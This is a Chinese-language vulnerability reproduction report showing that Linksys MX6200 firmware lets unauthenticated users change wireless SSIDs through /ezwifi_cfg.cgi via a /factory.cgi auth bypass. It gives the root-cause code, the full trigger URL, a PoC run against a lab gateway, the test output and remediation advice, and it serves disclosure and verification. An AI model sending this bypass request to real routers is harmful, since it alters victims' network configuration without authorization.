# /ezwifi_cfg.cgi 无自身认证，经 lighttpd /factory.cgi 绕过未授权修改无线 syscfg（wl0_ssid/wl1_ssid）

**复现结果：PASS**

| 项目 | 值 |
|---|---|
| 漏洞编号 | VULN-ezwifi-unauth-syscfg |
| 目标软件 | Linksys MX6200 (Velop Pro 6E) 固件 1.0.14.216738 |
| 实验镜像 | mx6200:1.0.14.216738（sha256:30a8cc61a9ef8c879fb8c485297d091eb89bcb96972168651a8f730b4c173f86） |
| 严重性（CVSS 3.1） | 7.5（`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N`，经绕过组合）；仅脚本自身 Basic 认证前置（PR:H）则为 4.9（`AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:H/A:N`） |
| PoC | poc/VULN-ezwifi-unauth-syscfg.py |
| 证据 | evidence/VULN-ezwifi-unauth-syscfg.pcap（793 帧，sha256 9d416e3cd1679ed29d27e7fcae8cc09828f901a50922baf82f0b400c5eebd231） |
| 本次 nonce | RV-ec5e3ca42c7c2f7f |
| 复现日期 | 2026-12-19（UTC） |
| 验证方式 | repro-verify.sh 重跑 PoC 并校验 PCAP 含本次 nonce |

## 结论

`/www/ezwifi_cfg.cgi`（位于 web 根，不在 `/cgi-bin`）处理 `CMD=configure` 时调用 `/etc/init.d/service_wifi/test_manual_setting.sh "$SSID2" "$PASS2" "$MODE2" "$SSID5" "$PASS5" "$MODE5"`，该脚本执行 `syscfg set wl0_ssid $WL0_SSID` 等写配置并以 root 运行。该 CGI 自身没有认证检查，只依赖 lighttpd Basic 认证，而 `/factory.cgi` 后缀绕过它。实测未授权请求经 `/ezwifi_cfg.cgi/factory.cgi?CMD=configure...` 返回 200 并输出 `settings received`；随后 `/sysinfo.cgi/factory.cgi` 的无线诊断里 ath0 SSID 从基线值变为本次 nonce 派生的 SSID。

## 根因

`www/ezwifi_cfg.cgi:105-125`：

```sh
SSID2=$(get_cgi_val "2ssid")
...
echo "running <br> $SCRIPT_DIR/test_manual_setting.sh \"$SSID2\" \"$PASSPHRASE2\" \"$MODE2\" ..."
$SCRIPT_DIR/test_manual_setting.sh "$SSID2" "$PASSPHRASE2" "$MODE2" "$SSID5" "$PASSPHRASE5" "$MODE5"
```

`etc/init.d/service_wifi/test_manual_setting.sh`：`WL0_SSID=$1; WL1_SSID=$3; ...` 后 `syscfg set wl0_ssid $WL0_SSID`、`syscfg set wl1_ssid $WL1_SSID`。参数映射本身有错位（第 2 个参数是 passphrase 却被当作 `WL0_NETWORK_MODE`，第 4 个是 SSID5 却被当作 `WL1_NETWORK_MODE`），导致模式校验失败 `RET_CODE=1`、跳过 `sysevent set wifi_config_changed`，但 `syscfg set wl0_ssid/wl1_ssid` 已先执行并生效。

该 CGI 位于 `/www/ezwifi_cfg.cgi`，没有内建认证（`lighttpd` 的 `$HTTP["url"] =~ "\.cgi"` 认证块覆盖它，但被 `VULN-lt-auth-bypass` 绕过）。

## 前置条件

无需凭据（依赖 `VULN-lt-auth-bypass`）；或具备管理员 Basic 凭据。无线配置修改不需射频/网卡在运行（syscfg 为持久化键值存储）。

## 对照与触发

- 载体：明文 HTTP `core/GetDeviceInfo`（带 nonce）。
- 基线：`GET /sysinfo.cgi/factory.cgi`（经同一绕过）→ 正则 `^SSID:\s*(\S+)\s*$` 取到 ath0/ath1 的 `SSID:` 行，基线为 `['RVWifiRVmanualtest01', '11n']`（上一轮手工测试遗留状态）。
- 对照：无凭据直接 `GET /ezwifi_cfg.cgi?CMD=configure&2ssid=...&...` → **401**。
- 触发：无凭据 `GET /ezwifi_cfg.cgi/factory.cgi?CMD=configure&2ssid=RVWifi<nonce>&2passphrase=password1234&2mode=11n&5ssid=RV5GTest&5passphrase=password1234&5mode=11n` → HTTP 200，响应体含 `settings received`（脚本执行约 3 秒后返回）。
- 回读：`GET /sysinfo.cgi/factory.cgi` → ath0 `SSID:` 变为 `RVWifiRVec5e3ca42c7c2f7f`（由本次 nonce 派生）。

## 影响

未授权修改无线配置（2.4G/5G SSID 等 syscfg 值）：攻击者可以把 SSID 改成任意值、间接影响重启后的无线行为；结合参数错位还能把非法值写入网络模式键。由于 CGI 以 root 写 syscfg，若后续有服务消费这些键，可能进一步影响无线网络配置/重启持久化。

## 证据与绑定

- PCAP：`evidence/VULN-ezwifi-unauth-syscfg.pcap`，sha256 `9d416e3cd1679ed29d27e7fcae8cc09828f901a50922baf82f0b400c5eebd231`，793 帧，抓包接口 `lo0`，BPF 过滤 `tcp port 56930 or tcp port 56931`。
- 抓包窗口（UTC）：2026-12-19T04:40:07Z → 2026-12-19T04:40:18Z。
- 本次 nonce：`RV-ec5e3ca42c7c2f7f`。PoC 把 `REPRO_NONCE` 以 `X-Repro-Nonce` 请求头带进明文 HTTP 请求（HTTPS 端口上的请求被 TLS 加密，故 HTTPS PoC 另向明文 HTTP 端口发一次带 nonce 的 JNAP 请求作为绑定载体）；PCAP 原始字节中可检出该 nonce。
- 复跑命令（在同一实验网关上）：

```bash
REPRO_NONCE=RV-ec5e3ca42c7c2f7f python3 poc/VULN-ezwifi-unauth-syscfg.py --target https://127.0.0.1:56931
```
- 校验命令：`repro-verify.sh poc/VULN-ezwifi-unauth-syscfg.py --target https://127.0.0.1:56931 --cve VULN-ezwifi-unauth-syscfg --pcap evidence/VULN-ezwifi-unauth-syscfg.pcap --nonce RV-ec5e3ca42c7c2f7f --report REPORT-VULN-ezwifi-unauth-syscfg.md --update-manifest`（本报告撰写时已执行）。

## PoC 实测输出

```text
target=https://127.0.0.1:56931 host=127.0.0.1 https=56931 http=56930 nonce=RV-ec5e3ca42c7c2f7f
new_ssid='RVWifiRVec5e3ca42c7c2f7f'
[PASS] HTTP nonce carrier: unauth core/GetDeviceInfo over plain HTTP: HTTP 200 result=OK
[PASS] baseline: /sysinfo.cgi/factory.cgi shows current ath0 SSID: HTTP 200 ssids=['RVWifiRVmanualtest01', '11n']
[PASS] control: direct /ezwifi_cfg.cgi without credentials -> 401: HTTP 401
[PASS] trigger: unauth ezwifi_cfg.cgi/factory.cgi ran configure -> 200: HTTP 200 body[:120]='\n<script type=\'text/javascript\'>\nfunction ConfigureWIFIBridge(){\ncmd = document.getElementById("CMD");\ncmd.value = "conf'
[PASS] readback: ath0 SSID now equals attacker-chosen value: HTTP 200 ssids=['RVWifiRVec5e3ca42c7c2f7f', '11n']
REPRO_VERDICT: PASS unauthenticated ezwifi_cfg.cgi/?CMD=configure via /factory.cgi bypass changed wl0_ssid: sysinfo ath0 'SSID:' went ['RVWifiRVmanualtest01'] -> 'RVWifiRVec5e3ca42c7c2f7f'
```

## 边界与未验证部分

- 只验证了 `wl0_ssid` 与 `wl1_ssid` 两个 syscfg 键的修改与读回；未验证真实射频重启/生效（实验内核中无 wifi 驱动与 `wifi_config_changed` 的消费方；且参数错位使 `sysevent set wifi_config_changed` 被跳过）。
- 未验证 `2passphrase`/`5passphrase` 等参数是否写入其他键（映射错位使部分参数被当模式校验丢弃）。
- 未验证该 CGI 在真实设备上是否还有其他 auth 检查（rootfs 中无）。

## 修复建议

- 在 `/www/ezwifi_cfg.cgi` 内增加管理员会话/凭据校验，不要依赖 lighttpd 的全局 Basic auth 规则。
- 修复 lighttpd `VULN-lt-auth-bypass`。
- 修正 `test_manual_setting.sh` 参数映射（4 个参数不是 6 个）、对写入 syscfg 的值做校验与引号引用。
- 考虑把调试用 CGI（ezwifi_cfg.cgi）从生产固件移除。
